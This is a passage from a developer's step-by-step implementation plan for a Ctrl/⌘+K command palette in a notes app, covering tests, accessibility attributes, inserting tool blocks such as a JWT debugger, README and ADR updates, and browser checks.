    - Do the same with `metaKey`.
  - `opens from inside the editor` (Review Focus 5): focus the editor's `contentDOM`, press Ctrl+K on it, and the palette opens.
  - `arrow keys and Enter run the highlighted command`:
    1. Type `jwt`.
    2. Press ArrowDown, then Enter.
    3. The second-ranked command runs.
  - `Insert block inserts at the cursor`: with a note open, run `Insert JWT Debugger block`. The note text contains `` ```tool:jwt `` and the card renders.
  - `Escape returns focus`: open the palette from the editor, press Escape, and `document.activeElement` is the editor's `contentDOM`.
  - `Ctrl+K again closes it`: with the palette open, Ctrl+K closes it and focus goes back to where it was.
- [ ] **Step 3: Run** `npx vitest run src/shell/palette.test.js src/shell/CommandPalette.test.jsx`. Expected: FAIL.
- [ ] **Step 4: Implement.**
  - **Keyboard listener.**
    - Shell adds one `keydown` listener on `window` with `{ capture: true }`.
    - The listener checks `(event.ctrlKey || event.metaKey) && event.key.toLowerCase() === 'k'`.
    - When it matches, it calls `preventDefault()` and opens the palette.
    - It records `document.activeElement` so focus can be restored on close.
  - **Palette dialog.**
    - The dialog is `role="dialog"`, `aria-modal="true"` and `aria-label="Command palette"`.
    - It contains a combobox input and a `listbox` of `option`s, using `aria-activedescendant`.
    - Clicking the backdrop closes it.
  - **What each command does.**
    - A **Notes** command opens that note.
    - A **Tools** command opens the tool tab.
    - A **Views** command opens that view.
    - An **Insert block** command calls `insertText(serializeBlock(slug, { input: adapter?.defaults ?? {}, output: '' }))`.
    - When the tool has no adapter, Insert block inserts `` '```tool:' + slug + '\n```' ``.
    - The **Actions** group has `New note`.
  - **Tool card.** Its Open in tab button opens the tool tab.
- [ ] **Step 5: Update the docs.**
  - In `README.md`, document Ctrl/⌘ K and tool blocks.
  - In the ADR, tick action item 4 with the note "phase 1 ships 6 saved adapters; the other 34 are embedded until phase 1b".
  - In the follow-ups file, add a "Phase 1b" section that lists the 34 tools without adapters.
- [ ] **Step 6: Run** `npm test`, `npm run lint` and `npm run build`. Expected: PASS.
- [ ] **Step 7: Check in the browser** with the dev server.
  - Ctrl+K inserts a JWT block, and decoding a token saves the output.
  - The output survives a reload.
  - A `tool:xss` block embeds the XSS Generator, and the page title stays the note's.
  - Undo reverts a block edit.
  - Live preview hides `**` off the cursor line.
- [ ] **Step 8: Commit** with the message `feat(shell): command palette with note, tool and block commands`.
